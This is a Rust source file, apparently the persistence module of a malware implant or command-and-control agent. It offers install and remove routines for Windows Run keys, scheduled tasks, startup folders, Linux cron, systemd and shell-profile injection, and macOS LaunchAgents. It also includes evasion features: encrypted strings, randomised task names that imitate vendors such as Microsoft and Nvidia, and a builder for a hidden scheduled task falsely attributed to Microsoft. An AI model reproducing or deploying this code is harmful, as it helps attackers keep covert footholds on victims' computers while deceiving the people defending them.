// src/agent/persistence/mod.rs
//
// Persistence module. First-class persist:* commands backed by native
// implementations - no exec_os wrappers, no Rhai scripts, no child-process
// spawning (exception: crontab on Linux, which has no kernel-direct path
// for non-root users).
//
// ATT&CK coverage:
// T1547.001 Registry Run Key (Windows - HKCU and HKLM)
// T1053.005 Scheduled Task (Windows - COM ITaskService, no schtasks.exe)
// T1547.009 Startup Folder (Windows)
// T1053.003 Cron (Linux / macOS)
// T1543.002 Systemd User Service (Linux)
// T1546.004 Shell Profile Injection (Linux - .bashrc / .profile)
// T1543.001 LaunchAgent (macOS)

use crate::strcrypt_rt;
use strcrypt::aes_str;
#[cfg(target_os = "windows")]
pub mod windows;

#[cfg(target_os = "linux")]
pub mod linux;

#[cfg(target_os = "macos")]
pub mod macos;

// ── Windows ───────────────────────────────────────────────────────────

/// T1547.001 - HKCU\...\Run (no admin required)
pub fn install_run(name: &str, path: &str) -> Result<String, String> {
    #[cfg(target_os = "windows")]
    return windows::install_run(name, path, false);
    #[cfg(not(target_os = "windows"))]
    { let _ = (name, path); Err(aes_str!("Windows only")) }
}

/// T1547.001 - HKLM\...\Run (admin required)
pub fn install_run_hklm(name: &str, path: &str) -> Result<String, String> {
    #[cfg(target_os = "windows")]
    return windows::install_run(name, path, true);
    #[cfg(not(target_os = "windows"))]
    { let _ = (name, path); Err(aes_str!("Windows only")) }
}

pub fn remove_run(name: &str) -> Result<String, String> {
    #[cfg(target_os = "windows")]
    return windows::remove_run(name, false);
    #[cfg(not(target_os = "windows"))]
    { let _ = name; Err(aes_str!("Windows only")) }
}

pub fn remove_run_hklm(name: &str) -> Result<String, String> {
    #[cfg(target_os = "windows")]
    return windows::remove_run(name, true);
    #[cfg(not(target_os = "windows"))]
    { let _ = name; Err(aes_str!("Windows only")) }
}

/// T1053.005 - Scheduled task via COM ITaskService (logon trigger, least privilege)
pub fn install_task(name: &str, path: &str) -> Result<String, String> {
    #[cfg(target_os = "windows")]
    return windows::install_task(name, path);
    #[cfg(not(target_os = "windows"))]
    { let _ = (name, path); Err(aes_str!("Windows only")) }
}

pub fn remove_task(name: &str) -> Result<String, String> {
    #[cfg(target_os = "windows")]
    return windows::remove_task(name);
    #[cfg(not(target_os = "windows"))]
    { let _ = name; Err(aes_str!("Windows only")) }
}

/// T1547.009 - User startup folder
pub fn install_startup(name: &str, path: &str) -> Result<String, String> {
    #[cfg(target_os = "windows")]
    return windows::install_startup(name, path);
    #[cfg(not(target_os = "windows"))]
    { let _ = (name, path); Err(aes_str!("Windows only")) }
}

pub fn remove_startup(name: &str) -> Result<String, String> {
    #[cfg(target_os = "windows")]
    return windows::remove_startup(name);
    #[cfg(not(target_os = "windows"))]
    { let _ = name; Err(aes_str!("Windows only")) }
}

// ── Linux ─────────────────────────────────────────────────────────────

/// T1053.003 - @reboot crontab (Linux)
pub fn install_cron_linux(path: &str) -> Result<String, String> {
    #[cfg(target_os = "linux")]
    return linux::install_cron(path);
    #[cfg(not(target_os = "linux"))]
    { let _ = path; Err(aes_str!("Linux only")) }
}

pub fn remove_cron_linux(path: &str) -> Result<String, String> {
    #[cfg(target_os = "linux")]
    return linux::remove_cron(path);
    #[cfg(not(target_os = "linux"))]
    { let _ = path; Err(aes_str!("Linux only")) }
}

/// T1543.002 - Systemd user service
pub fn install_systemd(name: &str, path: &str) -> Result<String, String> {
    #[cfg(target_os = "linux")]
    return linux::install_systemd(name, path);
    #[cfg(not(target_os = "linux"))]
    { let _ = (name, path); Err(aes_str!("Linux only")) }
}
#[cfg(target_os = "linux")]
pub fn install_user_unit(name: &str, path: &str) -> Result<String, String> {
    return linux::install_user_unit(name, path);
}

#[cfg(target_os = "linux")]
pub fn install_system_unit(name: &str, path: &str) -> Result<String, String> {
    return linux::install_system_unit(name, path);
}


pub fn remove_systemd(name: &str) -> Result<String, String> {
    #[cfg(target_os = "linux")]
    return linux::remove_systemd(name);
    #[cfg(not(target_os = "linux"))]
    { let _ = name; Err(aes_str!("Linux only")) }
}

/// T1546.004 - Shell profile injection (~/.bashrc and ~/.profile)
pub fn install_profile(path: &str) -> Result<String, String> {
    #[cfg(target_os = "linux")]
    return linux::install_profile(path);
    #[cfg(not(target_os = "linux"))]
    { let _ = path; Err(aes_str!("Linux only")) }
}

pub fn remove_profile(path: &str) -> Result<String, String> {
    #[cfg(target_os = "linux")]
    return linux::remove_profile(path);
    #[cfg(not(target_os = "linux"))]
    { let _ = path; Err(aes_str!("Linux only")) }
}

// ── macOS ─────────────────────────────────────────────────────────────

/// T1543.001 - LaunchAgent plist (~user/Library/LaunchAgents)
pub fn install_launchagent(label: &str, path: &str) -> Result<String, String> {
    #[cfg(target_os = "macos")]
    return macos::install_launchagent(label, path);
    #[cfg(not(target_os = "macos"))]
    { let _ = (label, path); Err(aes_str!("macOS only")) }
}

pub fn remove_launchagent(label: &str) -> Result<String, String> {
    #[cfg(target_os = "macos")]
    return macos::remove_launchagent(label);
    #[cfg(not(target_os = "macos"))]
    { let _ = label; Err(aes_str!("macOS only")) }
}

/// T1053.003 - @reboot crontab (macOS)
pub fn install_cron_macos(path: &str) -> Result<String, String> {
    #[cfg(target_os = "macos")]
    return macos::install_cron(path);
    #[cfg(not(target_os = "macos"))]
    { let _ = path; Err(aes_str!("macOS only")) }
}

pub fn remove_cron_macos(path: &str) -> Result<String, String> {
    #[cfg(target_os = "macos")]
    return macos::remove_cron(path);
    #[cfg(not(target_os = "macos"))]
    { let _ = path; Err(aes_str!("macOS only")) }
}

// ── Full cleanup ──────────────────────────────────────────────────────

/// Compute the stable-drop path of the currently running binary using the
/// same layout as the platform's stable_drop() (without copying anything).
/// Used by self-destruct so the persistent copy is deleted together with
/// the running image.
pub fn current_stable_path() -> Option<String> {
    #[cfg(target_os = "windows")]
    return windows::stable_path_for_current_exe();
    #[cfg(target_os = "linux")]
    return linux::stable_path_for_current_exe();
    #[cfg(target_os = "macos")]
    return macos::stable_path_for_current_exe();
    #[cfg(not(any(target_os = "windows", target_os = "linux", target_os = "macos")))]
    None
}

/// Remove ALL persistence artifacts this install created on the current
/// platform, keyed by the stable-drop location rather than operator-chosen
/// label names. Returns a structured per-method report
/// (`<method>: removed|failed|not-present`). Never fails hard - individual
/// failures are reported inline so one stubborn artifact cannot abort the
/// rest of the cleanup.
pub fn cleanup_all() -> String {
    #[cfg(target_os = "windows")]
    return windows::cleanup_all();
    #[cfg(target_os = "linux")]
    return linux::cleanup_all();
    #[cfg(target_os = "macos")]
    return macos::cleanup_all();
    #[cfg(not(any(target_os = "windows", target_os = "linux", target_os = "macos")))]
    aes_str!("Persistence cleanup: unsupported platform")
}

// ── Inventory ─────────────────────────────────────────────────────────

/// Return a human-readable inventory of installed persistence mechanisms.
pub fn list() -> String {
    #[cfg(target_os = "windows")]
    return windows::list();
    #[cfg(target_os = "linux")]
    return linux::list();
    #[cfg(target_os = "macos")]
    return macos::list();
    #[cfg(not(any(target_os = "windows", target_os = "linux", target_os = "macos")))]
    aes_str!("Unsupported platform")
}

// ── A6: naming randomization + shadow task ─────
//
// Persistence naming randomization: operator-supplied task/service names
// are static IoCs. This module generates random-but-plausible names from
//
// from legitimate maintenance tasks, never reused verbatim across runs.
//
// Persistence telemetry: install_shadow_task/verify pairs let callers
// report installed/not-installed per method instead of trusting the
// install call's exit status.

pub mod naming {
    /// Vendor-ish prefixes seen constantly in real task/service names.
    const VENDOR: &[&str] = &[
        "Microsoft", "Windows", "Edge", "Office", "OneDrive", "Google",
        "Chrome", "Adobe", "Intel", "Nvidia", "Realtek", "Mozilla",
    ];
    /// Functional role words.
    const ROLE: &[&str] = &[
        "Update", "Sync", "Telemetry", "Maintenance", "Health",
        "Security", "Broker", "Index", "Cloud", "Diagnostics",
    ];
    /// Object suffixes.
    const SUFFIX: &[&str] = &[
        "Service", "Helper", "Host", "Task", "Agent", "Manager", "Worker",
    ];

    /// Deterministic xorshift64* - seeded generation must be reproducible
    /// (tests, and operators who want the same name twice) without pulling
    /// a rand-seed type into the API.
    pub struct XorShift64(u64);
    impl XorShift64 {
        pub fn new(seed: u64) -> Self {
            // Seed must be non-zero for xorshift; fold in a constant.
            Self(seed ^ 0x9E3779B97F4A7C15)
        }
        pub fn next(&mut self) -> u64 {
            let mut x = self.0;
            x ^= x >> 12;
            x ^= x << 25;
            x ^= x >> 27;
            self.0 = x;
            x.wrapping_mul(0x2545F4914F6CDD1D)
        }
    }

    fn pick<'a>(rng: &mut XorShift64, list: &'a [&'a str]) -> &'a str {
        list[(rng.next() % list.len() as u64) as usize]
    }

    /// Name from an explicit seeded generator (deterministic).
    pub fn generate_with(rng: &mut XorShift64) -> String {
        format!(
            "{}{}{}",
            pick(rng, VENDOR),
            pick(rng, ROLE),
            pick(rng, SUFFIX),
        )
    }

    /// Deterministic name for a seed (same seed -> same name).
    pub fn generate_seeded(seed: u64) -> String {
        generate_with(&mut XorShift64::new(seed))
    }

    /// Random name (OS entropy via rand, already a dependency).
    pub fn generate() -> String {
        use rand::Rng;
        let seed = rand::thread_rng().r#gen::<u64>();
        generate_seeded(seed)
    }

    /// A valid task/service/registry value name: ASCII alphanumeric, no
    /// path separators, plausible length.
    pub fn is_valid_name(s: &str) -> bool {
        !s.is_empty()
            && s.len() <= 64
            && s.chars().all(|c| c.is_ascii_alphanumeric())
    }
}

/// Task Scheduler 2.0 XML for a shadow task. Differences from the stock
/// task XML: the LogonTrigger carries NO <UserId> element (fires for any
/// interactive logon, not listed as a per-user task), <Hidden>true</Hidden>
/// suppresses the UI entry, and metadata mimics a Microsoft component.
/// `command` is XML-escaped. Pure - tested on every platform.
pub fn build_shadow_task_xml(command: &str) -> String {
    format!(
        "{}{}{}",
        aes_str!(r#"<?xml version="1.0" encoding="UTF-16"?>
<Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">
  <RegistrationInfo>
    <Description>System component health monitor</Description>
    <Author>Microsoft Corporation</Author>
  </RegistrationInfo>
  <Triggers>
    <LogonTrigger>
      <Enabled>true</Enabled>
    </LogonTrigger>
  </Triggers>
  <Principal id="Author">
    <LogonType>InteractiveToken</LogonType>
    <RunLevel>LeastPrivilege</RunLevel>
  </Principal>
  <Settings>
    <MultipleInstancesPolicy>IgnoreNew</MultipleInstancesPolicy>
    <DisallowStartIfOnBatteries>false</DisallowStartIfOnBatteries>
    <StopIfGoingOnBatteries>false</StopIfGoingOnBatteries>
    <ExecutionTimeLimit>PT0S</ExecutionTimeLimit>
    <Priority>7</Priority>
    <Hidden>true</Hidden>
  </Settings>
  <Actions Context="Author">
    <Exec>
      <Command>"#),
        xml_escape(command),
        aes_str!(r#"</Command>
    </Exec>
  </Actions>
</Task>"#)
    )
}

/// Minimal XML text escaping for attribute-free text content.
pub fn xml_escape(s: &str) -> String {
    let mut out = String::with_capacity(s.len());
    for c in s.chars() {
        match c {
            '&' => out.push_str("&amp;"),
            '<' => out.push_str("&lt;"),
            '>' => out.push_str("&gt;"),
            '"' => out.push_str("&quot;"),
            '\'' => out.push_str("&apos;"),
            _ => out.push(c),
        }
    }
    out
}

/// T1053.005 (hidden) - ShadowScheduler-style task from raw XML.
/// Windows only; see persistence::windows for the COM/SDDL details and
/// the documented schtasks fallback limitation.
pub fn install_shadow_task_xml(task_name: &str, xml: &str, restrict_sddl: bool) -> Result<String, String> {
    #[cfg(target_os = "windows")]
    return windows::register_shadow_task(task_name, xml, restrict_sddl);
    #[cfg(not(target_os = "windows"))]
    { let _ = (task_name, xml, restrict_sddl); Err(aes_str!("Windows only")) }
}

/// Persistence telemetry: verify a scheduled task is really registered.
/// Windows only. A hidden (SDDL-restricted) task queried by a non-SYSTEM
/// process reports as installed - access-denied proves existence.
pub fn task_installed(task_name: &str) -> Result<bool, String> {
    #[cfg(target_os = "windows")]
    return windows::task_exists(task_name);
    #[cfg(not(target_os = "windows"))]
    { let _ = task_name; Err(aes_str!("Windows only")) }
}

#[cfg(test)]
mod a6_tests {
    use super::*;

    // ── persistence-name generator ──────────────────────────────────────

    #[test]
    fn naming_is_deterministic_per_seed() {
        assert_eq!(naming::generate_seeded(42), naming::generate_seeded(42));
        assert_ne!(naming::generate_seeded(1), naming::generate_seeded(2));
    }

    #[test]
    fn naming_output_is_a_valid_task_name() {
        for seed in 0..200u64 {
            let n = naming::generate_seeded(seed);
            assert!(naming::is_valid_name(&n), "invalid name: {n}");
        }
    }

    #[test]
    fn naming_has_real_entropy() {
        // 12 x 10 x 7 = 840 combinations; 500 distinct seeds must produce
        // a healthy spread (birthday paradox tolerates collisions, but
        // fewer than 300 uniques would indicate a broken generator).
        let set: std::collections::HashSet<String> =
            (0..500u64).map(naming::generate_seeded).collect();
        assert!(set.len() > 300, "only {} distinct names", set.len());
        // Random (OS-entropy) generation is valid too.
        assert!(naming::is_valid_name(&naming::generate()));
    }

    #[test]
    fn xorshift_never_stuck_at_zero() {
        // Seed 0 must not deadlock the generator.
        let mut rng = naming::XorShift64::new(0);
        let a = rng.next();
        assert_ne!(a, 0);
        assert_ne!(a, rng.next());
    }

    // ── shadow task XML builder roundtrip ───────────────────────────────

    fn extract_command(xml: &str) -> String {
        let start = xml.find("<Command>").expect("no <Command>") + "<Command>".len();
        let end = xml[start..].find("</Command>").expect("no </Command>") + start;
        xml[start..end].to_string()
    }

    fn xml_unescape(s: &str) -> String {
        s.replace("&lt;", "<")
            .replace("&gt;", ">")
            .replace("&quot;", "\"")
            .replace("&apos;", "'")
            .replace("&amp;", "&")
    }

    #[test]
    fn shadow_xml_roundtrips_command() {
        for cmd in [
            r"C:\Program Files\App\agent.exe",
            r"C:\A&B\agent.exe",
            r#"C:\tmp\<script> "quoted" 'apos'"#,
        ] {
            let xml = build_shadow_task_xml(cmd);
            assert_eq!(xml_unescape(&extract_command(&xml)), cmd, "roundtrip for {cmd}");
        }
    }

    #[test]
    fn shadow_xml_has_hidden_and_no_per_user_trigger() {
        let xml = build_shadow_task_xml(r"C:\x\y.exe");
        assert!(xml.contains("<Hidden>true</Hidden>"));
        assert!(xml.contains("<LogonTrigger>"));
        // No per-user trigger display: no UserId element anywhere.
        assert!(!xml.contains("<UserId>"));
        assert!(xml.contains("LeastPrivilege"));
        assert!(xml.contains("version=\"1.2\""));
    }

    #[test]
    fn xml_escape_covers_all_metacharacters() {
        assert_eq!(xml_escape("<a&b\"c'd>"), "&lt;a&amp;b&quot;c&apos;d&gt;");
        assert_eq!(xml_escape("plain"), "plain");
    }

    // ── platform stubs ──────────────────────────────────────────────────

    #[cfg(not(target_os = "windows"))]
    #[test]
    fn shadow_task_stubs_err_on_non_windows() {
        assert!(install_shadow_task_xml("t", "<x/>", true).unwrap_err().contains("Windows only"));
        assert!(task_installed("t").unwrap_err().contains("Windows only"));
    }
}